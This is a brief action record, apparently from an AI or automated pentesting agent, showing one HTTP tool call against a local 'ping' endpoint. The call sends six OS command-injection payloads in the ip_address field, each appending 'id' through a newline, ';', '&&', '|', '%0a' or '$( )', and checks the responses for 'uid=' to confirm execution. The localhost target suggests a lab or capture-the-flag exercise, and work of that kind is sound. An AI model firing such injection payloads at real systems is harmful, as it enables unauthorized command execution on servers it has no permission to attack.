# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"keyword":"uid=","max-requests":6,"method":"POST","url":"http://127.0.0.1:32843/ping","variables":{"payload":["127.0.0.1\nid","127.0.0.1;id","127.0.0.1 \u0026\u0026 id","127.0.0.1 | id","127.0.0.1%0aid","127.0.0.1$(id)"]}},"identifier":"ping_injection_variants"}
```

